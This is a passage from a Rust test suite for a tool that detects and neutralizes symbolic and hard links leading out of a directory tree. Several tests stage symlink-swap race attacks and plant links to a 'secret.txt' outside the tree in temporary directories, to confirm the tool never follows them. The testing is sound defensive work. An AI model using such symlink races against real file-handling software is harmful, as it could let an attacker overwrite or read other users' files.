        assert_eq!(std::fs::read_to_string(&victim).expect("r"), "owner's", "the owner's file was written through a link");
        assert_eq!(done.replaced.len() + done.refused.len(), 1500);
        for n in &names {
            assert!(std::fs::symlink_metadata(root.join(n)).is_ok_and(|m| m.file_type().is_file()), "{n} is a plain note");
        }
    }

    /// #40 Z3-F01: a folder swapped for a symlink to an owner's folder while its links are replaced
    /// is refused; nothing in the owner's folder is removed or written.
    #[test]
    fn a_folder_swapped_for_a_link_while_links_are_replaced_is_never_followed() {
        let (d, root, _out) = setup();
        let (hot, bait) = (root.join("hot"), d.path().join("bait"));
        std::fs::create_dir_all(&hot).expect("mkdir");
        std::fs::create_dir_all(&bait).expect("mkdir");
        for i in 0..400 {
            symlink("../../../x", hot.join(format!("l{i:03}"))).expect("link");
            std::fs::write(bait.join(format!("l{i:03}")), "owner's").expect("w");
        }
        let racer = race::swap_folder_for_link(&root, "hot", &bait);
        // (A look that meets the swapped folder says it could not look: nothing was touched then.)
        let _ = neutralize(&root, 100_000, T);
        racer.finish();
        for i in 0..400 {
            let p = bait.join(format!("l{i:03}"));
            assert_eq!(std::fs::read_to_string(&p).expect("still there"), "owner's", "{p:?} was removed or written");
        }
    }

    /// #40 Z3-F01, deterministic: what changed between the look and the replacement is refused or
    /// left alone, and never followed.
    #[test]
    fn a_name_that_changed_since_the_look_is_refused_or_left_and_never_followed() {
        let (d, root, out) = setup();
        let link = |rel: &str, to: &str| (PathBuf::from(rel), to.to_string());
        // The folder was swapped for a link to an owner's folder with the same names in it.
        std::fs::write(out.join("l"), "owner's").expect("w");
        symlink(&out, root.join("swapped")).expect("link");
        let r = replace_links(&root, vec![link("swapped/l", "../x")]);
        assert_eq!((r.replaced.len(), r.refused.clone()), (0, vec![PathBuf::from("swapped/l")]));
        assert_eq!(std::fs::read_to_string(out.join("l")).expect("r"), "owner's", "not removed, not written");
        // A link retargeted after the look is left and reported (#40 Z3-F01 review); a name now a
        // file or a folder, or gone, has nothing to replace.
        symlink("elsewhere", root.join("retargeted")).expect("link");
        std::fs::write(root.join("now-a-file"), "mine").expect("w");
        let r =
            replace_links(&root, vec![link("retargeted", "../x"), link("now-a-file", "../x"), link("sub", "../x"), link("gone", "../x")]);
        assert_eq!(r, Neutralized { replaced: vec![], refused: vec![PathBuf::from("retargeted")], unlooked: vec![] });
        assert!(root.join("retargeted").is_symlink());
        assert_eq!(std::fs::read_to_string(root.join("now-a-file")).expect("r"), "mine");
        // A link whose text is the one looked at is replaced, one level down too.
        symlink("../../../x", root.join("sub/deep")).expect("link");
        let r = replace_links(&root, vec![link("sub/deep", "../../../x")]);
        assert_eq!(r.replaced, [PathBuf::from("sub/deep")]);
        // The root itself being a link refuses everything.
        let alias = d.path().join("alias");
        symlink(&root, &alias).expect("link");
        symlink("../../../x", root.join("again")).expect("link");
        let r = replace_links(&alias, vec![link("again", "../../../x")]);
        assert_eq!((r.replaced.len(), r.refused), (0, vec![PathBuf::from("again")]));
        assert!(root.join("again").is_symlink());
        // A replacement that cannot be written is refused, not dropped.
        use std::os::unix::fs::PermissionsExt as _;
        symlink("../../../x", root.join("sub/locked")).expect("link");
        std::fs::set_permissions(root.join("sub"), std::fs::Permissions::from_mode(0o555)).expect("chmod");
        let r = replace_links(&root, vec![link("sub/locked", "../../../x")]);
        std::fs::set_permissions(root.join("sub"), std::fs::Permissions::from_mode(0o755)).expect("chmod");
        // (running as root writes it anyway)
        assert!(r.refused == [PathBuf::from("sub/locked")] || r.replaced == [PathBuf::from("sub/locked")], "{r:?}");
    }

    #[test]
    fn a_copy_gets_the_note_for_a_link_out_and_copies_one_inside() {
        let (_d, root, out) = setup();
        let root = std::fs::canonicalize(root).expect("a real path, as a copy has it");
        symlink(out.join("secret.txt"), root.join("out")).expect("link");
        symlink("sub", root.join("in")).expect("link");
        let note = copy_note(&root, &root, out.join("secret.txt").as_os_str()).expect("leads out");
        assert!(note.contains("secret.txt") && note.contains("replaced a symbolic link"), "{note}");
        assert_eq!(copy_note(&root, &root, std::ffi::OsStr::new("sub")), None, "inside: copied as a link");
        assert_eq!(copy_note(&root, &root.join("sub"), std::ffi::OsStr::new("../sub")), None, "up and down again stays inside");
        let up = copy_note(&root, &root.join("sub"), std::ffi::OsStr::new("../../outside/x")).expect("climbs out by its text");
        assert!(up.contains("../../outside/x"));
        assert!(copy_note(&root, Path::new("/elsewhere"), std::ffi::OsStr::new("x")).is_some(), "a folder not inside the tree");
        assert!(!symlink_leads_out(&root.join("missing"), &root.join("out")), "a folder that is not there leads nowhere");
        assert!(!symlink_leads_out(&root, Path::new("/")), "a name with no parent folder leads nowhere");
    }

    #[test]
    fn a_large_tree_is_looked_through_and_what_leads_out_is_found() {
        let (_d, root, out) = setup();
        // 50,000 files in 250 folders, more than the old 200,000-entry cap would matter for but enough to
        // keep every walker busy; the cap here is the real one.
        for dir in 0..250 {
            let d = root.join(format!("d{}/e{}", dir % 10, dir));
            std::fs::create_dir_all(&d).expect("mkdir");
            for f in 0..200 {
                std::fs::write(d.join(format!("f{f}")), "").expect("w");
            }
        }
        symlink(out.join("secret.txt"), root.join("d3/e43/link")).expect("link");
        std::fs::hard_link(out.join("secret.txt"), root.join("d7/e97/hard")).expect("hard link out");
        std::fs::hard_link(root.join("d1/e1/f1"), root.join("d2/e2/inside")).expect("hard link inside");
        let found = escaping_links(&root, SCAN_LIMIT, T).expect("looked through");
        assert_eq!(
            keys(&found),
            ["d3/e43/link", "d7/e97/hard"],
            "the same names a one-folder look finds; the link between two names inside is not one"
        );
        assert_eq!(hard_links_out(&[&root], SCAN_LIMIT, T), HardLinks::Found(vec![root.join("d7/e97/hard")]));
        // A smaller cap still means "not looked", with the number it was.
        assert!(escaping_links(&root, 10_000, T).is_none());
        assert_eq!(hard_links_out(&[&root], 10_000, T), HardLinks::Unchecked(root.clone(), Stop::Entries(10_000)));
    }

    #[test]
    fn a_reader_that_panics_still_frees_its_place() {
        let todo = Mutex::new(Todo { folders: Vec::new(), busy: 1 });
        let more = Condvar::new();
        let panicked = std::thread::scope(|s| {
            s.spawn(|| {
                let _reading = Reading { todo: &todo, more: &more };
                panic!("a reader fails mid-folder");
            })
            .join()
            .is_err()
        });
        assert!(panicked);
        assert_eq!(todo.lock().unwrap_or_else(PoisonError::into_inner).busy, 0, "no other thread waits for it");
    }

    #[test]
    fn an_unreadable_folder_is_why_a_hard_link_look_gave_up() {
        use std::os::unix::fs::PermissionsExt as _;
        let (_d, root, _out) = setup();
        std::fs::create_dir_all(root.join("locked")).expect("mkdir");
        std::fs::set_permissions(root.join("locked"), std::fs::Permissions::from_mode(0o000)).expect("chmod");
        let unreadable = std::fs::read_dir(root.join("locked")).is_err();
        let look = hard_links_out(&[&root], 100, T);
        std::fs::set_permissions(root.join("locked"), std::fs::Permissions::from_mode(0o755)).expect("chmod");
        if unreadable {
            assert_eq!(look, HardLinks::Unchecked(root, Stop::Unreadable));
        }
    }
}
